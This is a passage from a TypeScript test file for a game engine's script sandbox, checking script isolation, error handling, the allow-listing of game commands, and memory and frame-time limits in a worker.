  it('forge is not shared between two consecutive compilations', () => {
    const reported: string[] = [];

    // Script 1: tries to attach a property to its forge object
    const hooks1 = compileSandboxed(`
      function onStart() {
        try { forge.injected = 'pwned'; } catch (_e) {}
      }
    `, {});

    // Script 2: compiled with a completely separate forge object
    const hooks2 = compileSandboxed(`
      function onStart() {
        forge.report(typeof forge.injected);
      }
    `, { report: (v: string) => reported.push(v) });

    hooks1.onStart!();
    hooks2.onStart!();

    // Script 2's forge is a fresh object with no 'injected' property
    expect(reported[0]).toBe('undefined');
  });
});

// ---------------------------------------------------------------------------
// 8. Error isolation — one hook crashing does not suppress others
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Error Isolation', () => {
  it('all three hooks are extractable even if onStart throws at runtime', () => {
    const hooks = compileSandboxed(`
      function onStart() { throw new Error('boom'); }
      function onUpdate(_dt) {}
      function onDestroy() {}
    `);
    expect(hooks.onStart).toBeTypeOf('function');
    expect(hooks.onUpdate).toBeTypeOf('function');
    expect(hooks.onDestroy).toBeTypeOf('function');
    expect(() => hooks.onStart!()).toThrow('boom');
    expect(() => hooks.onUpdate!(0.016)).not.toThrow();
    expect(() => hooks.onDestroy!()).not.toThrow();
  });

  it('onUpdate throwing does not affect onDestroy', () => {
    const hooks = compileSandboxed(`
      function onUpdate(_dt) { throw new Error('tick error'); }
      function onDestroy() {}
    `);
    expect(() => hooks.onUpdate!(0.016)).toThrow('tick error');
    expect(() => hooks.onDestroy!()).not.toThrow();
  });

  it('handles scripts that throw non-Error objects', () => {
    const hooks = compileSandboxed(`
      function onStart() { throw 'string error'; }
    `);
    expect(() => hooks.onStart!()).toThrow('string error');
  });

  it('handles scripts that throw null', () => {
    const hooks = compileSandboxed(`
      function onStart() { throw null; }
    `);
    expect(() => hooks.onStart!()).toThrow();
  });

  it('handles scripts that throw numbers', () => {
    const hooks = compileSandboxed(`
      function onStart() { throw 42; }
    `);
    expect(() => hooks.onStart!()).toThrow();
  });
});

// ---------------------------------------------------------------------------
// 9. Forge API defensive behavior
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Forge API Defensive Behavior', () => {
  it('forge API methods receive correct arguments', () => {
    let capturedArgs: number[] | null = null;
    const hooks = compileSandboxed(`
      function onStart() { forge.setPosition(10, 20, 30); }
    `, { setPosition: (x: number, y: number, z: number) => { capturedArgs = [x, y, z]; } });
    hooks.onStart!();
    expect(capturedArgs).toEqual([10, 20, 30]);
  });

  it('frozen forge sub-API resists overwrite from script', () => {
    let originalCalled = false;
    const frozenForge = Object.freeze({
      physics: Object.freeze({
        applyForce: () => { originalCalled = true; },
      }),
    });

    const hooks = compileSandboxed(`
      function onStart() {
        try { forge.physics = { applyForce: function() {} }; } catch (_e) {}
        forge.physics.applyForce(0, 10, 0);
      }
    `, frozenForge);
    hooks.onStart!();
    expect(originalCalled).toBe(true);
  });

  it('accessing nonexistent sub-API throws inside script, not during compilation', () => {
    const hooks = compileSandboxed(`
      let threw = false;
      function onStart() {
        try { forge.doesNotExist.method(); }
        catch (_e) { threw = true; }
      }
    `);
    expect(hooks.onStart).toBeTypeOf('function');
    expect(() => hooks.onStart!()).not.toThrow();
  });
});

// ---------------------------------------------------------------------------
// 10. Command payload structure
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Command Payload Structure', () => {
  it('all forge-generated commands have string cmd fields on the whitelist', () => {
    const commands: { cmd: string; [key: string]: unknown }[] = [];
    const forge = {
      setPosition: (eid: string, x: number, y: number, z: number) =>
        commands.push({ cmd: 'update_transform', entityId: eid, position: [x, y, z] }),
      applyForce: (eid: string, fx: number, fy: number, fz: number) =>
        commands.push({ cmd: 'apply_force', entityId: eid, force: [fx, fy, fz], isImpulse: false }),
      playAudio: (eid: string) =>
        commands.push({ cmd: 'play_audio', entityId: eid }),
    };

    const hooks = compileSandboxed(`
      function onStart() {
        forge.setPosition('e1', 1, 2, 3);
        forge.applyForce('e1', 0, -9.8, 0);
        forge.playAudio('sfx1');
      }
    `, forge);
    hooks.onStart!();

    for (const cmd of commands) {
      expect(typeof cmd.cmd).toBe('string');
      expect(SCRIPT_ALLOWED_COMMANDS.has(cmd.cmd)).toBe(true);
    }
  });

  it('rejects commands with non-string cmd values from whitelist check', () => {
    const badValues = [42, null, undefined, ['update_transform'], { name: 'update_transform' }];
    for (const v of badValues) {
      expect(typeof v === 'string' && SCRIPT_ALLOWED_COMMANDS.has(v as string)).toBe(false);
    }
  });

  it('update_transform command has the correct payload shape', () => {
    const commands: { cmd: string; entityId?: string; position?: number[] }[] = [];
    const hooks = compileSandboxed(`
      function onStart() { forge.setPosition('hero', 5, 0, -3); }
    `, {
      setPosition: (eid: string, x: number, y: number, z: number) =>
        commands.push({ cmd: 'update_transform', entityId: eid, position: [x, y, z] }),
    });
    hooks.onStart!();

    expect(commands).toHaveLength(1);
    expect(commands[0].cmd).toBe('update_transform');
    expect(commands[0].entityId).toBe('hero');
    expect(commands[0].position).toEqual([5, 0, -3]);
  });
});

// ---------------------------------------------------------------------------
// 11. Edge cases
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Edge Cases', () => {
  it('handles a script with only comments', () => {
    const hooks = compileSandboxed(`
      // This script has no functions
      /* Just comments */
    `);
    expect(hooks.onStart).toBeUndefined();
    expect(hooks.onUpdate).toBeUndefined();
  });

  it('handles a script with deeply nested closures', () => {
    let reached = false;
    const hooks = compileSandboxed(`
      function onStart() {
        function outer() {
          function inner() {
            function deepest() { forge.signal(); }
            deepest();
          }
          inner();
        }
        outer();
      }
    `, { signal: () => { reached = true; } });
    hooks.onStart!();
    expect(reached).toBe(true);
  });

  it('handles a script with arrow functions', () => {
    let received = -1;
    const hooks = compileSandboxed(`
      const compute = (x) => x * 2;
      function onStart() { forge.set(compute(5)); }
    `, { set: (v: number) => { received = v; } });
    hooks.onStart!();
    expect(received).toBe(10);
  });

  it('handles scripts with async function declarations', () => {
    // Async functions compile fine; the sandbox does not await them
    const hooks = compileSandboxed(`
      async function onStart() {}
    `);
    expect(hooks.onStart).toBeTypeOf('function');
  });

  it('handles very long scripts without crashing the compiler', () => {
    const manyLines = Array.from({ length: 500 }, (_, i) => `const _v${i} = ${i};`).join('\n');
    const hooks = compileSandboxed(`
      ${manyLines}
      function onStart() {}
    `);
    expect(hooks.onStart).toBeTypeOf('function');
  });

  it('handles scripts with template literals', () => {
    let msg = '';
    const hooks = compileSandboxed(`
      function onStart() {
        const name = 'world';
        forge.log(\`hello \${name}\`);
      }
    `, { log: (m: string) => { msg = m; } });
    hooks.onStart!();
    expect(msg).toBe('hello world');
  });

  it('handles scripts with destructuring assignment', () => {
    const results: number[] = [];
    const hooks = compileSandboxed(`
      function onStart() {
        const [a, b, c] = [1, 2, 3];
        const { x, y } = { x: 10, y: 20 };
        forge.report(a + b + c + x + y);
      }
    `, { report: (v: number) => results.push(v) });
    hooks.onStart!();
    expect(results).toEqual([36]);
  });

  it('handles scripts with spread operator', () => {
    let sum = 0;
    const hooks = compileSandboxed(`
      function onStart() {
        const nums = [1, 2, 3];
        const extended = [...nums, 4, 5];
        forge.report(extended.reduce((a, b) => a + b, 0));
      }
    `, { report: (v: number) => { sum = v; } });
    hooks.onStart!();
    expect(sum).toBe(15);
  });
});

// ---------------------------------------------------------------------------
// 12. Worker integration: complete security flow
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Full Worker Security Flow', () => {
  beforeEach(async () => {
    postedMessages = [];
    workerOnMessage = null;
    vi.resetModules();

    const mockSelf = {
      postMessage: (msg: Record<string, unknown>) => {
        postedMessages.push(structuredClone(msg));
      },
      onmessage: null as ((e: { data: Record<string, unknown> }) => void) | null,
    };
    vi.stubGlobal('self', mockSelf);

    await import('../scriptWorker');
    workerOnMessage = mockSelf.onmessage;
  });

  it('disabled scripts are never executed and produce no output', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'disabled',
        enabled: false,
        source: `function onStart() { forge.log('should not run'); }`,
      }],
      entities: {},
      entityInfos: {},
    });

    expect(getMessages('log')).toHaveLength(0);
    expect(getMessages('error')).toHaveLength(0);
    expect(getMessages('commands')).toHaveLength(0);
  });

  it('compilation errors emit error messages without crashing the worker', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'broken',
        enabled: true,
        source: `function onStart( {  // syntax error`,
      }],
      entities: {},
      entityInfos: {},
    });

    const errors = getMessages('error');
    expect(errors.length).toBeGreaterThanOrEqual(1);
    expect(errors[0].entityId).toBe('broken');
    expect(errors[0].message as string).toContain('Compilation error');
  });

  it('a broken script does not prevent a subsequent good script from running', () => {
    sendToWorker({
      type: 'init',
      scripts: [
        {
          entityId: 'broken',
          enabled: true,
          source: `function onStart( { // syntax error`,
        },
        {
          entityId: 'good',
          enabled: true,
          source: `function onStart() { forge.log('good ran'); }`,
        },
      ],
      entities: {},
      entityInfos: {},
    });

    const logs = getMessages('log');
    const goodLog = logs.find(l => l.message === 'good ran');
    expect(goodLog).toBeDefined();
  });

  it('stop message clears all scripts so subsequent ticks produce no output', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'runner',
        enabled: true,
        source: `function onUpdate() { forge.log('tick'); }`,
      }],
      entities: {},
      entityInfos: {},
    });
    clearMessages();

    sendToWorker({ type: 'stop' });
    clearMessages();

    sendToWorker({ type: 'tick', dt: 0.016, elapsed: 0.016, entities: {} });

    expect(getMessages('log')).toHaveLength(0);
    expect(getMessages('commands')).toHaveLength(0);
  });

  it('re-initializing clears shared state from previous session', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'e1',
        enabled: true,
        source: `function onStart() { forge.state.set('x', 99); }`,
      }],
      entities: {},
      entityInfos: {},
    });
    clearMessages();

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'e2',
        enabled: true,
        source: `function onStart() { forge.log('x=' + forge.state.get('x')); }`,
      }],
      entities: {},
      entityInfos: {},
    });

    const logs = getMessages('log');
    const stateLog = logs.find(l => typeof l.message === 'string' && l.message.startsWith('x='));
    expect(stateLog).toBeDefined();
    // After re-init the shared state is reset; x is undefined
    expect(stateLog!.message as string).toBe('x=undefined');
  });

  it('collision callbacks are cleared after stop', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'ent',
        enabled: true,
        source: `
          function onStart() {
            forge.physics.onCollisionEnter('ent', (other) => forge.log('hit: ' + other));
          }
        `,
      }],
      entities: { ent: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { ent: { name: 'Ent', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    sendToWorker({ type: 'stop' });
    clearMessages();

    sendToWorker({ type: 'COLLISION_EVENT', entityA: 'ent', entityB: 'other', started: true });

    expect(getMessages('log')).toHaveLength(0);
  });

  it('multiple scripts share state through forge.state within the same session', () => {
    sendToWorker({
      type: 'init',
      scripts: [
        {
          entityId: 'writer',
          enabled: true,
          source: `function onStart() { forge.state.set('score', 42); }`,
        },
        {
          entityId: 'reader',
          enabled: true,
          source: `function onStart() { forge.log('score=' + forge.state.get('score')); }`,
        },
      ],
      entities: {},
      entityInfos: {},
    });

    const logs = getMessages('log');
    const scoreLog = logs.find(l => typeof l.message === 'string' && l.message.includes('score='));
    expect(scoreLog).toBeDefined();
    expect(scoreLog!.message as string).toBe('score=42');
  });

  it('onDestroy is called for all scripts on stop, including those that log', () => {
    sendToWorker({
      type: 'init',
      scripts: [
        {
          entityId: 'a',
          enabled: true,
          source: `function onDestroy() { forge.log('a destroyed'); }`,
        },
        {
          entityId: 'b',
          enabled: true,
          source: `function onDestroy() { forge.log('b destroyed'); }`,
        },
      ],
      entities: {},
      entityInfos: {},
    });
    clearMessages();

    sendToWorker({ type: 'stop' });

    const logs = getMessages('log');
    const aLog = logs.find(l => l.message === 'a destroyed');
    const bLog = logs.find(l => l.message === 'b destroyed');
    expect(aLog).toBeDefined();
    expect(bLog).toBeDefined();
  });

  it('onDestroy error does not prevent UI clear message from being sent', () => {
    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'crasher',
        enabled: true,
        source: `function onDestroy() { throw new Error('destroy crash'); }`,
      }],
      entities: {},
      entityInfos: {},
    });
    clearMessages();

    sendToWorker({ type: 'stop' });

    // Error should be reported
    const errors = getMessages('error');
    expect(errors.length).toBeGreaterThanOrEqual(1);
    expect(errors[0].message as string).toContain('destroy crash');

    // UI clear should still be sent despite the error
    const uiMsgs = getMessages('ui');
    expect(uiMsgs.length).toBeGreaterThanOrEqual(1);
    const clearMsg = uiMsgs.find(m => Array.isArray(m.elements) && (m.elements as unknown[]).length === 0);
    expect(clearMsg).toBeDefined();
  });
});

// ---------------------------------------------------------------------------
// 13. Memory limit detection
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Memory Limit Detection', () => {
  let mockSelf: {
    postMessage: (msg: Record<string, unknown>) => void;
    onmessage: ((e: { data: Record<string, unknown> }) => void) | null;
  };

  beforeEach(async () => {
    postedMessages = [];
    workerOnMessage = null;
    vi.resetModules();

    mockSelf = {
      postMessage: (msg: Record<string, unknown>) => {
        postedMessages.push(structuredClone(msg));
      },
      onmessage: null,
    };
    vi.stubGlobal('self', mockSelf);

    await import('../scriptWorker');
    workerOnMessage = mockSelf.onmessage;
  });

  it('terminates scripts when heap usage exceeds the configured limit', () => {
    // Set a very low memory limit (1 MB) so even normal execution triggers it
    sendToWorker({ type: 'set_limits', memoryLimitMb: 1 });

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'mem-hog',
        enabled: true,
        source: `function onUpdate() { forge.log('tick'); }`,
      }],
      entities: { 'mem-hog': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { 'mem-hog': { name: 'MemHog', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    // Stub performance.memory to return a heap exceeding our 1 MB limit
    const originalPerformance = (globalThis as Record<string, unknown>).performance;
    vi.stubGlobal('performance', {
      now: () => 0,
      memory: { usedJSHeapSize: 2 * 1024 * 1024 }, // 2 MB
    });

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { 'mem-hog': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    // Restore performance
    vi.stubGlobal('performance', originalPerformance);

    const errors = getMessages('error');
    const memError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('memory limit exceeded'),
    );
    expect(memError).toBeDefined();
  });

  it('a tick stopped by the memory guard still ends with tick_done', () => {
    // The memory guard leaves the tick early; the tick still returned, so the
    // runner's watchdog must still hear about it (#10286).
    sendToWorker({ type: 'set_limits', memoryLimitMb: 1 });
    sendToWorker({
      type: 'init',
      scripts: [{ entityId: 'mem-hog', enabled: true, source: `function onUpdate() {}` }],
      entities: { 'mem-hog': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { 'mem-hog': { name: 'MemHog', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    const originalPerformance = (globalThis as Record<string, unknown>).performance;
    vi.stubGlobal('performance', { now: () => 0, memory: { usedJSHeapSize: 2 * 1024 * 1024 } });
    sendToWorker({ type: 'tick', dt: 0.016, elapsed: 0.016, entities: {} });
    vi.stubGlobal('performance', originalPerformance);

    expect(getMessages('error').some(e => typeof e.message === 'string' && e.message.includes('memory limit exceeded'))).toBe(true);
    expect(postedMessages[postedMessages.length - 1]).toEqual({ type: 'tick_done' });
    expect(getMessages('tick_done')).toHaveLength(1);
  });

  it('memory error message includes heap usage and limit', () => {
    sendToWorker({ type: 'set_limits', memoryLimitMb: 1 });

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'mem-hog',
        enabled: true,
        source: `function onUpdate() {}`,
      }],
      entities: { 'mem-hog': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { 'mem-hog': { name: 'MemHog', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    const originalPerformance = (globalThis as Record<string, unknown>).performance;
    vi.stubGlobal('performance', {
      now: () => 0,
      memory: { usedJSHeapSize: 75 * 1024 * 1024 }, // 75 MB
    });

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { 'mem-hog': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    vi.stubGlobal('performance', originalPerformance);

    const errors = getMessages('error');
    const memError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('memory limit exceeded'),
    );
    expect(memError).toBeDefined();
    // Message should contain both "MB" references (usage + limit)
    const msgText = memError!.message as string;
    expect(msgText).toContain('MB');
    expect(msgText).toContain('limit');
  });

  it('does not terminate scripts when heap is within limit', () => {
    sendToWorker({ type: 'set_limits', memoryLimitMb: 100 });

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'fine',
        enabled: true,
        source: `function onUpdate() { forge.log('running'); }`,
      }],
      entities: { fine: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { fine: { name: 'Fine', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    const originalPerformance = (globalThis as Record<string, unknown>).performance;
    vi.stubGlobal('performance', {
      now: () => 0,
      memory: { usedJSHeapSize: 10 * 1024 * 1024 }, // 10 MB (well within 100 MB)
    });

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { fine: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    vi.stubGlobal('performance', originalPerformance);

    const errors = getMessages('error');
    const memError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('memory limit exceeded'),
    );
    expect(memError).toBeUndefined();

    const logs = getMessages('log');
    expect(logs.find(l => l.message === 'running')).toBeDefined();
  });

  it('memory limit is configurable via set_limits message', () => {
    // Default is 50 MB; override to 200 MB and verify it is accepted
    sendToWorker({ type: 'set_limits', memoryLimitMb: 200 });

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'cfg',
        enabled: true,
        source: `function onUpdate() { forge.log('ok'); }`,
      }],
      entities: { cfg: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { cfg: { name: 'Cfg', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    const originalPerformance = (globalThis as Record<string, unknown>).performance;
    vi.stubGlobal('performance', {
      now: () => 0,
      // 100 MB — would trigger default 50 MB limit, but NOT the overridden 200 MB limit
      memory: { usedJSHeapSize: 100 * 1024 * 1024 },
    });

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { cfg: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    vi.stubGlobal('performance', originalPerformance);

    const errors = getMessages('error');
    const memError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('memory limit exceeded'),
    );
    // Should NOT have triggered because 100 MB < 200 MB custom limit
    expect(memError).toBeUndefined();
  });
});

// ---------------------------------------------------------------------------
// 14. Frame time limit detection
// ---------------------------------------------------------------------------

describe('Script Sandbox Security: Frame Time Limit Detection', () => {
  let mockNow: number;

  beforeEach(async () => {
    postedMessages = [];
    workerOnMessage = null;
    mockNow = 0;
    vi.resetModules();

    const mockSelf = {
      postMessage: (msg: Record<string, unknown>) => {
        postedMessages.push(structuredClone(msg));
      },
      onmessage: null as ((e: { data: Record<string, unknown> }) => void) | null,
    };
    vi.stubGlobal('self', mockSelf);

    // Stub performance.now so we can control elapsed time
    vi.stubGlobal('performance', {
      now: () => mockNow,
      memory: undefined,
    });

    await import('../scriptWorker');
    workerOnMessage = mockSelf.onmessage;
  });

  const start = (source: string) => sendToWorker({ type: 'init', scripts: [
    { entityId: 'slow', enabled: true, source }, { entityId: 'other', enabled: true, source: 'function onUpdate() { forge.log("other"); }' },
  ], entities: {}, entityInfos: {} });
  /** One update after the other. Each script takes the time that it adds to `clock.now` itself. */
  const update = (count: number, between = 1) => {
    for (let i = 0; i < count; i += 1) {
      sendToWorker({ type: 'tick', dt: 0.016, elapsed: 0.016, entities: {} });
      mockNow += between;
    }
  };
  const said = (words: string) => getMessages('log').filter(({ message }) => message === words).length;
  /** What the scripts call to let time pass. */
  const spend = (ms: number) => { mockNow += ms; };

  // The rule itself is tested in slowScripts.test.ts.
  it('stops only the script that leaves the game no time, with its callbacks, and says why', () => {
    (globalThis as unknown as { spend: typeof spend }).spend = spend;
    start('forge.game.onWin(function () { forge.log("won"); }); function onUpdate() { spend(500); forge.log("slow"); }');
    update(30);
    expect(getMessages('script_timeout')).toEqual([{
      type: 'script_timeout', entityId: 'slow', hookName: 'onUpdate or a callback',
      message: 'For five seconds it took nearly all the time, and the game managed only 2.0 updates a second.',
    }]);
    expect(said('slow')).toBe(10);
    expect(said('other')).toBe(30);
    sendToWorker({ type: 'GAME_EVENT', eventName: 'game_win' });
    expect(said('won')).toBe(0);
  });

  it('counts callbacks with the updates, and fast ones do not excuse a slow update', () => {
    start('forge.game.onWin(function () { spend(1); }); function onUpdate() { spend(500); }');
    for (let i = 0; i < 12; i += 1) {
      update(1);
      for (let hit = 0; hit < 10; hit += 1) sendToWorker({ type: 'GAME_EVENT', eventName: 'game_win' });
    }
    expect(getMessages('script_timeout')).toHaveLength(1);
  });

  it('names a script that is a burden once, and lets it go on', () => {
    start('function onUpdate() { spend(120); forge.log("slow"); }');
    update(200);
    expect(getMessages('script_timeout')).toEqual([]);
    expect(getMessages('script_slow')).toEqual([{
      type: 'script_slow', entityId: 'slow', message: 'It takes more than half of the time, and the game manages 8.3 updates a second. A game runs smoothly at 60.',
    }]);
    expect(said('slow')).toBe(200);
  });

  it('names scripts that are a burden only together, and lets them go on', () => {
    sendToWorker({ type: 'init', scripts: ['a', 'b', 'c'].map((entityId, index) => ({ entityId, enabled: true, source: `function onUpdate() { spend(${30 + index}); }` })), entities: {}, entityInfos: {} });
    update(200);
    expect(getMessages('script_timeout')).toEqual([]);
    expect(getMessages('script_slow')).toEqual([expect.objectContaining({ entityId: 'c', others: ['b', 'a'], message: expect.stringContaining('All scripts together') })]);
  });

  it('lets a script go on after one long moment, and begins anew with each game', () => {
    start('var n = 0; function onUpdate() { n += 1; if (n === 3) spend(4900); }');
    update(500);
    for (let game = 0; game < 3; game += 1) {
      start('function onUpdate() { spend(1000); }');
      update(4);
    }
    expect([...getMessages('script_timeout'), ...getMessages('script_slow')]).toEqual([]);
  });

  it('lets a script go on whose start took long', () => {
    let calls = 0;
    vi.stubGlobal('performance', { now: () => (calls++ === 0 ? 0 : 3000), memory: undefined });
    sendToWorker({ type: 'init', scripts: [{ entityId: 'a', enabled: true, source: 'function onStart() {} function onUpdate() { forge.log("alive"); }' }], entities: {}, entityInfos: {} });
    expect(getMessages('script_timeout')).toEqual([]);
    expect(getMessages('log').map(({ message }) => message)).toEqual(['onStart took 3000 ms. Until it ends, the game does not respond.']);
    sendToWorker({ type: 'tick', dt: 0.016, elapsed: 0.016, entities: {} });
    expect(getMessages('log').at(-1)).toMatchObject({ message: 'alive' });
  });

  it('emits a warn-level log when frame time exceeds warn threshold but not limit', () => {
    sendToWorker({ type: 'set_limits', frameTimeWarnMs: 10 });

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'slightly-slow',
        enabled: true,
        source: `function onUpdate(_dt) {}`,
      }],
      entities: { 'slightly-slow': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { 'slightly-slow': { name: 'SlightlySlow', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    let callCount = 0;
    vi.stubGlobal('performance', {
      // Returns 20ms elapsed — above 10ms warn threshold, below 100ms limit
      // The first two are the start of the update and of the script.
      now: () => callCount++ < 2 ? 0 : 20,
      memory: undefined,
    });

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { 'slightly-slow': { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    const errors = getMessages('error');
    const timeError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('frame time limit exceeded'),
    );
    // Should NOT have terminated
    expect(timeError).toBeUndefined();

    const logs = getMessages('log');
    const warnLog = logs.find(l =>
      l.level === 'warn' && typeof l.message === 'string' && l.message.includes('ms'),
    );
    expect(warnLog).toBeDefined();
  });

  it('does not warn or error for a fast frame', () => {
    sendToWorker({ type: 'set_limits', frameTimeWarnMs: 16 });

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'fast',
        enabled: true,
        source: `function onUpdate(_dt) {}`,
      }],
      entities: { fast: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { fast: { name: 'Fast', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    // 1ms elapsed — well within both thresholds
    let callCount = 0;
    vi.stubGlobal('performance', {
      now: () => callCount++ === 0 ? 0 : 1,
      memory: undefined,
    });

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { fast: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    const errors = getMessages('error');
    const timeError = errors.find(e =>
      typeof e.message === 'string' && e.message.includes('frame time'),
    );
    expect(timeError).toBeUndefined();

    const logs = getMessages('log');
    const warnLog = logs.find(l =>
      l.level === 'warn' && typeof l.message === 'string' && l.message.includes('ms'),
    );
    expect(warnLog).toBeUndefined();
  });

  it('frame time limits are configurable via set_limits', () => {
    // Override both thresholds
    sendToWorker({ type: 'set_limits', frameTimeWarnMs: 50 });

    sendToWorker({
      type: 'init',
      scripts: [{
        entityId: 'configurable',
        enabled: true,
        source: `function onUpdate(_dt) {}`,
      }],
      entities: { configurable: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
      entityInfos: { configurable: { name: 'Configurable', type: 'Cube', colliderRadius: 1 } },
    });
    clearMessages();

    // 30ms elapsed — would warn at default 16ms, but not at our 50ms threshold
    let callCount = 0;
    vi.stubGlobal('performance', {
      now: () => callCount++ === 0 ? 0 : 30,
      memory: undefined,
    });

    sendToWorker({
      type: 'tick',
      dt: 0.016,
      elapsed: 0.016,
      entities: { configurable: { position: [0, 0, 0], rotation: [0, 0, 0], scale: [1, 1, 1] } },
    });

    const errors = getMessages('error');
    expect(errors.find(e =>
      typeof e.message === 'string' && e.message.includes('frame time'),
    )).toBeUndefined();

    const logs = getMessages('log');
    expect(logs.find(l =>
      l.level === 'warn' && typeof l.message === 'string' && l.message.includes('ms'),
    )).toBeUndefined();
  });
});
